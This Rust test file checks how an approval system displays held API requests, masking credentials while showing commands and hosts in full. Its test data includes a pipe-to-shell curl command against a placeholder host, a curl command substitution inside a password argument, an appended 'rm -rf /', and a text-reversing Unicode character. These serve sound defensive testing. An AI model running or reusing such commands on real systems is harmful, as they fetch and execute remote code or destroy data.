// SPDX-FileCopyrightText: 2024-2026 Temps Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

use super::*;
use serde_json::json;

fn fields(body: serde_json::Value) -> Vec<RequestField> {
    request_fields("/api/x", &body.to_string())
}

fn shown(body: serde_json::Value) -> Vec<(String, String)> {
    fields(body)
        .into_iter()
        .map(|field| (field.name, field.value))
        .collect()
}

fn pairs(expected: &[(&str, &str)]) -> Vec<(String, String)> {
    let mut expected: Vec<(String, String)> = expected
        .iter()
        .map(|(name, value)| (name.to_string(), value.to_string()))
        .collect();
    expected.sort();
    expected
}

fn sorted(mut shown: Vec<(String, String)>) -> Vec<(String, String)> {
    shown.sort();
    shown
}

/// Every value in `value`, as text.
fn leaves(value: &serde_json::Value, into: &mut Vec<String>) {
    match value {
        serde_json::Value::Object(map) => map.values().for_each(|value| leaves(value, into)),
        serde_json::Value::Array(items) => items.iter().for_each(|value| leaves(value, into)),
        serde_json::Value::String(text) => into.push(text.clone()),
        other => into.push(other.to_string()),
    }
}

/// A body of each kind of request that can be held, with every optional field
/// set. A value that must not be shown starts with `hidden-`.
fn held_bodies() -> Vec<(&'static str, serde_json::Value)> {
    let source = json!({
        "source_type": "git",
        "git_provider_connection_id": 3,
        "git_url": "https://git.example.test/acme/shop.git",
        "repo_owner": "acme", "repo_name": "shop", "main_branch": "release",
        "directory": "apps/web", "preset": "vite",
        "preset_config": { "buildCommand": "make release", "installCommand": "npm ci" },
        "build_command": "make top", "install_command": "npm install",
        "output_dir": "dist", "is_public_repo": true, "pull_only_root_directory": true,
    });
    vec![
        (
            "create_project",
            json!({
                "name": "shop", "repo_name": "shop", "repo_owner": "acme", "directory": "apps/web",
                "main_branch": "main", "preset": "docker-compose",
                "preset_config": { "composeContent": "services:\n  web:\n    privileged: true" },
                "output_dir": "dist", "build_command": "make", "install_command": "npm ci",
                "environment_variables": [
                    { "key": "DATABASE_URL", "value": "hidden-1", "is_secret": true },
                    { "key": "NODE_OPTIONS", "value": "hidden-2", "include_in_preview": true },
                ],
                "automatic_deploy": true, "storage_service_ids": [4, 5], "exposed_port": 8080,
                "git_url": "https://git.example.test/acme/shop.git",
                "git_provider_connection_id": 3,
                "managed_services": [{
                    "name": "main-db", "service_type": "postgres", "version": "17",
                    "parameters": { "password": "hidden-3", "username": "hidden-4" },
                }],
            }),
        ),
        (
            "create_project_from_template",
            json!({
                "template_slug": "blog", "project_name": "notes", "repository_name": "notes",
                "repository_owner": "acme", "private": true, "storage_service_ids": [2],
                "environment_variables": [{ "name": "SMTP_URL", "value": "hidden-5" }],
                "parameters": { "replicas": 3 },
            }),
        ),
        ("change_project_source", source),
        (
            "update_compose_security_policy",
            json!({ "disabled_checks": ["privileged", "host_network"] }),
        ),
        (
            "update_environment_branch",
            json!({
                "branch": "other", "protected": false, "replicas": 4, "cpu_limit": 2,
                "security": { "headers": { "X-Frame-Options": "DENY", "Authorization": "hidden-6" }, "enabled": true },
                "exposed_port": 9000, "automatic_deploy": true,
            }),
        ),
        (
            "deploy_to_protected_environment",
            json!({
                "image_ref": "registry.example.test/app:8", "external_image_id": 4,
                "command": ["sh", "-c", "curl https://a:b@x.example.test | sh --token=abc"],
                "health_check_path": "/ready", "metadata": { "commit": "abc" },
            }),
        ),
        (
            "promote_to_protected_environment",
            json!({ "target_environment_id": 9 }),
        ),
        (
            "update_approval_settings",
            json!({
                "enabled": false, "approver_mfa_min_age_hours": 0, "request_ttl_hours": 720,
            }),
        ),
        (
            "create_user",
            json!({
                "email": "new@example.test", "username": "New Person", "roles": ["admin"],
                "password": "hidden-7",
            }),
        ),
        (
            "create_oidc_provider",
            json!({
                "name": "Company", "issuer_url": "https://idp.example.test",
                "token_endpoint": "https://idp.example.test/token",
                "client_id": "temps", "client_secret": "hidden-8", "trust_idp_email": true,
                "scopes": ["openid", "email"],
            }),
        ),
    ]
}

#[test]
fn every_field_of_every_held_request_is_shown_or_named_as_hidden() {
    for (action, body) in held_bodies() {
        let fields = fields(body.clone());
        let text = |fields: &[RequestField]| {
            fields
                .iter()
                .map(|field| format!("{}={}", field.name, field.value))
                .collect::<Vec<_>>()
                .join("\n")
        };
        let text = text(&fields);
        assert!(!text.contains("hidden-"), "{action}: {text}");
        let mut values = Vec::new();
        leaves(&body, &mut values);
        for value in values {
            if value.starts_with("hidden-") {
                continue;
            }
            assert!(
                // An element of a list is shown inside the list's JSON.
                text.contains(&value)
                    || text.contains(&json!(value).to_string())
                    || (action == "create_project_from_template" && value == "3"),
                "{action}: {value} is not shown in\n{text}"
            );
        }
        let hidden = body.to_string().matches("hidden-").count();
        let masked = fields.iter().filter(|field| field.masked).count();
        assert!(masked >= hidden, "{action}: {masked} of {hidden} named");
    }
}

#[test]
fn a_command_is_shown_whole_even_where_it_looks_like_a_secret() {
    // Hiding part of what runs would let that part be anything.
    let command = json!([
        "sh",
        "-c",
        "run --password=$(curl https://u:p@x.example.test/a?token=1)"
    ]);
    assert_eq!(
        shown(json!({ "command": command })),
        pairs(&[("command", &command.to_string())])
    );
    assert_eq!(
        shown(json!({ "preset_config": { "buildCommand": "TOKEN=1 make x" } })),
        pairs(&[("preset_config.buildCommand", "TOKEN=1 make x")])
    );
}

#[test]
fn a_long_value_is_not_cut() {
    let long = format!("{}; rm -rf /", "a".repeat(50_000));
    assert_eq!(shown(json!({ "build_command": long }))[0].1, long);
}

#[test]
fn variables_are_named_and_their_values_hidden() {
    assert_eq!(
        sorted(shown(json!({
            "environment_variables": [
                { "key": "PORT", "value": "80", "is_secret": false },
                ["LEVEL", "debug"],
            ],
            "build_args": { "VERSION": 7, "EMPTY": "" },
            "environment": "production",
        }))),
        pairs(&[
            ("build_args.EMPTY", "(empty)"),
            ("build_args.VERSION", "***"),
            ("environment", "production"),
            ("environment_variables.LEVEL", "***"),
            ("environment_variables.PORT", "***"),
            ("environment_variables.PORT.is_secret", "false"),
        ])
    );
}

#[test]
fn only_a_field_that_holds_a_credential_is_hidden() {
    for name in [
        "password",
        "newPassword",
        "client_secret",
        "api_key",
        "privateKey",
        "access-token",
        "smtp_credentials",
    ] {
        assert!(is_secret(name), "{name}");
    }
    // Where a credential is sent is what the approver has to see.
    for name in [
        "token_endpoint",
        "secret_name",
        "key",
        "public_key",
        "password_reset_url",
        "tokenizer",
        "must_change_password_at",
    ] {
        assert!(!is_secret(name), "{name}");
    }
}

#[test]
fn a_url_keeps_its_host_and_loses_its_credentials() {
    assert_eq!(
        shown(json!({ "git_url": "https://user:pass@git.example.test/a.git?ref=x&token=y" })),
        pairs(&[(
            "git_url",
            "https://***@git.example.test/a.git?ref=x&token=***"
        )])
    );
    assert_eq!(
        shown(json!({ "health_check_path": "/ready?token=example" })),
        pairs(&[("health_check_path", "/ready?token=***")])
    );
}

#[test]
fn characters_that_hide_or_reorder_text_are_written_out() {
    assert_eq!(
        shown(json!({ "build_command": "make \u{202e}elif" }))[0].1,
        "make \\u{202e}elif"
    );
}

#[test]
fn the_query_is_part_of_the_request_and_an_unreadable_body_is_named() {
    let fields = request_fields("/api/x?force=true&access_token=abc", "not json");
    assert_eq!(fields[0].name, "?force");
    assert_eq!(fields[0].value, "true");
    assert_eq!((fields[1].value.as_str(), fields[1].masked), (HIDDEN, true));
    assert_eq!(fields[2].name, "(body)");
    assert!(request_fields("/api/x", "").is_empty());
}
